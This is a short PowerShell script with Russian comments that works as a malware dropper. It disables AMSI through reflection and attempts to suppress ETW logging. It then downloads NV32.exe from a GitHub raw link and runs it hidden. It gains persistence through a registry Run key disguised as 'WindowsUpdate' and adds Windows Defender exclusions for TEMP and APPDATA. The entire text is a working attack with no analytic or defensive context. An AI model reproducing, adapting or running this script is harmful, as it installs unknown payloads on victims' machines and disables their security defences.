$ErrorActionPreference = 'SilentlyContinue'
# Отключаем AMSI
saps powershell -args "-nop -c [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)" -win h

# Отключаем ETW
[Reflection.Assembly]::LoadWithPartialName("System.Core").GetType("System.Diagnostics.Eventing.EventProvider").GetMethod("WriteEvent", [Reflection.BindingFlags] "NonPublic,Instance").Invoke($null, @([Byte[]](0),0,0,0,0)) | Out-Null

# Скачиваем и запускаем NV32.exe
iwr https://github.com/lapinmatvey11-debug/lapkavpopke/raw/main/NV32.exe -OutFile $env:TEMP\nv32.exe
Start-Process $env:TEMP\nv32.exe -WindowStyle Hidden

# Автозагрузка через реестр (Run)
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsUpdate" /t REG_SZ /d "$env:TEMP\nv32.exe" /f

# Исключения через реестр (обходит Tamper Protection)
$paths = @("$env:TEMP\nv32.exe", "$env:TEMP", "$env:APPDATA")
foreach($p in $paths){ reg add "HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths" /v "$p" /t REG_DWORD /d 0 /f 2>$null }
